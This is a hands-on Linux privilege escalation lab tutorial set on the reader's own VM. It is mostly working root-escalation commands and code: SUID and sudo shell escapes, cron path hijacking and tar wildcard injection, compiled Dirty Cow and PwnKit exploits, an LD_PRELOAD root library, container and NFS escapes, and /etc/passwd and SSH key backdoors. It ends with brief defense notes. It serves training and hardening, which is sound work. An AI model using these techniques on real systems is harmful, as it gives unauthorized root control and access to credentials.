# Linux Privilege Escalation — Lab

## Overview

You have a low-priv shell on a target (your own VM). Your goal: become root. This is the most common post-exploitation task in real breaches.

---

## 1. Set Up Your Target VM

### Create a vulnerable VM

```bash
# On a fresh Ubuntu/Debian VM, run:
sudo adduser lowpriv
sudo apt install -y nmap netcat-openbsd

# Create SUID binaries for practice
sudo nano /usr/local/bin/suid_backup
sudo chmod u+s /usr/local/bin/suid_backup

# Set a cron job running as root
sudo crontab -e
# Add: * * * * * /home/lowpriv/cron_script.sh

# Create world-writable scripts
sudo chmod 777 /etc/update-motd.d/
```

Then SSH in as `lowpriv` and start the hunt.

---

## 2. Initial Enumeration — Know Your Target

### System info

```bash
uname -a
cat /etc/os-release
cat /proc/version
hostname

# Kernel exploits
lscpu | grep -E "Model|Architecture"
ls -la /boot | grep vmlinuz
```

### User info

```bash
id
whoami
sudo -l  # Can we run anything as root?
cat /etc/passwd
cat /etc/shadow 2>/dev/null
cat /etc/group
history
env
```

### Network

```bash
ip addr
ip route
ss -tulpn
cat /etc/hosts
cat /etc/resolv.conf
arp -a
```

### Running processes

```bash
ps aux
ps aux | grep root
top -b -n 1
```

---

## 3. Automated Enumeration

```bash
# Transfer and run enumeration scripts as lowpriv

# LinPEAS (best all-in-one)
wget https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh | tee linpeas_output.txt

# LinEnum
wget https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh
chmod +x LinEnum.sh
./LinEnum.sh

# Linux Exploit Suggester 2
wget https://raw.githubusercontent.com/jondonas/linux-exploit-suggester-2/master/linux-exploit-suggester-2.pl
perl linux-exploit-suggester-2.pl
```

---

## 4. SUID Bit — The Classic

Find all SUID binaries:

```bash
find / -perm -4000 -type f 2>/dev/null
```

### Check each against GTFOBins

https://gtfobins.github.io

```bash
# If bash has SUID (rare but possible)
bash -p

# If python has SUID
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# If vim has SUID
vim -c ':!/bin/bash'

# If find has SUID
find . -exec /bin/bash -p \; -quit

# If nmap has SUID
nmap --interactive
  !sh

# If base64 has SUID
LFILE=/etc/shadow
base64 "$LFILE" | base64 --decode
```

### Create your own SUID (if you can write as root)

```bash
echo 'int main(){setuid(0);execve("/bin/bash",NULL,NULL);}' > /tmp/root.c
gcc /tmp/root.c -o /tmp/rootshell
chmod u+s /tmp/rootshell
/tmp/rootshell
```

---

## 5. SUDO — Misconfigured Sudoers

```bash
sudo -l
```

If you see entries like:

```
User lowpriv may run the following on this host:
    (ALL) NOPASSWD: /usr/bin/vim
    (ALL) /usr/bin/apt
    (root) /usr/bin/python3
```

### Exploit each:

```bash
# Vim as root
sudo vim -c ':!/bin/bash'

# Apt as root
sudo apt update -o APT::Update::Pre-Invoke::=/bin/bash

# Python as root
sudo python3 -c 'import os; os.system("/bin/bash")'

# Less/More as root
sudo less /etc/shadow
  !/bin/bash

# Man as root
sudo man man
  !/bin/bash

# Tcpdump as root
sudo tcpdump -i any -w /tmp/cap -z /bin/bash

# Awk as root
sudo awk 'BEGIN {system("/bin/bash")}'
```

---

## 6. Cron Jobs — Race Conditions & Path Hijacking

### Find cron jobs

```bash
cat /etc/crontab
ls -la /etc/cron*
cat /var/spool/cron/crontabs/*
```

### If a cron job runs a script you can write to:

```bash
echo '#!/bin/bash' > /usr/local/bin/backup.sh
echo 'chmod u+s /bin/bash' >> /usr/local/bin/backup.sh
# Wait for cron to run it, then:
bash -p
```

### PATH hijacking

If cron uses a relative path like `backup.sh` without full path:

```bash
# Create a fake backup.sh in a writable directory
echo '#!/bin/bash' > /tmp/backup.sh
echo 'cp /bin/bash /tmp/rootbash && chmod u+s /tmp/rootbash' >> /tmp/backup.sh
chmod +x /tmp/backup.sh

# Modify PATH for the cron user
export PATH=/tmp:$PATH
```

### Wildcard injection

If a cron script runs `tar czf /backup.tar.gz *`:

```bash
cd /var/www/html
echo 'chmod u+s /bin/bash' > root.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh root.sh"
```
When tar runs, it executes the checkpoint action.

---

## 7. Kernel Exploits

### Check kernel version

```bash
uname -r
```

### Famous kernel exploits

| CVE | Kernel range | Name |
|---|---|---|
| CVE-2016-5195 | 2.6.22 - 4.8.3 | Dirty Cow |
| CVE-2021-4034 | All polkit versions | PwnKit |
| CVE-2023-2640 / CVE-2023-32629 | Ubuntu 5.19+ | GameOverlay |
| CVE-2021-3493 | 5.11 - 5.13 | overlayfs |

### Dirty Cow (classic)

```bash
# Check if vulnerable
cat /proc/version | grep -E "2.6.22|3.*|4.*" && echo "Likely vulnerable"

# Compile and run
wget https://raw.githubusercontent.com/dirtycow/dirtycow.github.io/master/dirtyc0w.c
gcc -pthread dirtyc0w.c -o dirtyc0w
./dirtyc0w /etc/passwd "root:\$6\$1234\$xxx:0:0:root:/root:/bin/bash"
# Then su with password "1234"
```

### PwnKit (CVE-2021-4034)

```bash
# Check if pkexec exists
which pkexec

# One-liner exploit
wget https://raw.githubusercontent.com/berdav/CVE-2021-4034/main/cve-2021-4034.c
gcc cve-2021-4034.c -o pwnkit
./pwnkit
```

---

## 8. Capabilities

```bash
# Find binaries with capabilities
getcap -r / 2>/dev/null
```

```
/usr/bin/python3.10 = cap_setuid+ep
```

```bash
# Exploit python with cap_setuid
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

### Dangerous capabilities

| Capability | What it allows |
|---|---|
| `cap_setuid+ep` | Set any UID (become root) |
| `cap_dac_override+ep` | Read/write any file |
| `cap_sys_admin+ep` | Mount, namespace operations |
| `cap_net_raw+ep` | Raw packet capture |
| `cap_sys_ptrace+ep` | Debug any process |

---

## 9. LXD/LXC Group

If the user is in the `lxd` group:

```bash
# Download a container image
lxc image import alpine.tar.gz alpine.tar.gz.root --alias alpine
lxc init alpine priv -c security.privileged=true
lxc config device add priv device disk source=/ path=/mnt/root
lxc start priv
lxc exec priv /bin/sh
# Now in /mnt/root — full host filesystem as root
```

---

## 10. Docker Group

If the user is in the `docker` group:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# Full root access to host filesystem
```

---

## 11. Shared Libraries — LD_PRELOAD

If `sudo -l` shows `env_keep+=LD_PRELOAD`:

```bash
# Create a shared library
cat > shell.c << 'EOF'
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setuid(0);
    setgid(0);
    system("/bin/bash");
}
EOF

gcc -fPIC -shared -o shell.so shell.c -nostartfiles
sudo LD_PRELOAD=/tmp/shell.so /usr/bin/some-allowed-command
```

---

## 12. NFS — No Root Squash

If an NFS share has `no_root_squash`:

```bash
# From your laptop (as root)
mount -t nfs TARGET_IP:/shared /mnt/nfs
echo 'int main(){setuid(0);execve("/bin/bash",NULL,NULL);}' > /mnt/nfs/shell.c
gcc /mnt/nfs/shell.c -o /mnt/nfs/shell
chmod u+s /mnt/nfs/shell

# On the target
cd /shared
./shell
```

---

## 13. Writable /etc/passwd

```bash
# Check if /etc/passwd is writable
ls -la /etc/passwd

# Generate a password hash
openssl passwd -6 password123

# Add a root user
echo "newroot:$6$hashhere:0:0:root:/root:/bin/bash" >> /etc/passwd
su newroot
# Password: password123
```

---

## 14. SSH Key Injection (if you can write to /root/.ssh/)

```bash
# Generate a key pair on your machine
ssh-keygen -t rsa -f root_key -N ""

# On target (as lowpriv), if you can write authorized_keys:
cat /home/lowpriv/root_key.pub >> /root/.ssh/authorized_keys 2>/dev/null

# From your machine
ssh -i root_key root@TARGET_IP
```

---

## 15. Full Escalation Pipeline

```bash
#!/bin/bash
# Priv esc pipeline - run as lowpriv user on target

echo "=== LINUX PRIVILEGE ESCALATION ==="
echo ""

# 1. Who am I?
echo "[1] Current user:"
id

# 2. Sudo permissions
echo ""
echo "[2] Sudo -l:"
sudo -l 2>/dev/null

# 3. SUID binaries
echo ""
echo "[3] SUID binaries:"
find / -perm -4000 -type f 2>/dev/null | xargs -I{} ls -la {} 2>/dev/null

# 4. Writable /etc/passwd
echo ""
echo "[4] Writable /etc/passwd:"
if [ -w /etc/passwd ]; then echo "VULNERABLE"; fi

# 5. Writable crons
echo ""
echo "[5] Writable cron dirs:"
ls -la /etc/cron* 2>/dev/null | grep -E "^-rwx|drwxrwx"

# 6. Kernel version
echo ""
echo "[6] Kernel:"
uname -r

# 7. Capabilities
echo ""
echo "[7] Dangerous capabilities:"
getcap -r / 2>/dev/null | grep -E "cap_setuid|cap_dac_override|cap_sys_admin|cap_net_raw"

# 8. Groups
echo ""
echo "[8] Dangerous groups:"
groups | grep -E "docker|lxd|admin|sudo|wheel"

# 9. NFS exports
echo ""
echo "[9] NFS exports:"
cat /etc/exports 2>/dev/null
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `linpeas.sh` | Full automated enumeration |
| `linux-exploit-suggester` | Find kernel exploits |
| `GTFOBins` | SUID/sudo binary exploitation reference |
| `pspy` | Monitor processes without root |
| `getcap` | Find file capabilities |

---

## Defense Notes

- **Keep your kernel updated** — most local exploits target old kernels
- **Audit SUID binaries** — remove SUID from anything that doesn't need it
- **Restrict sudo** — use `sudo -l` to review who can run what
- **No docker/LXD group for non-root users**
- **Mount /tmp with noexec** — prevents executing compiled exploits
- **Use AppArmor/SELinux** — limits damage even after priv esc
- After this lab: audit your own VM for every vector listed here
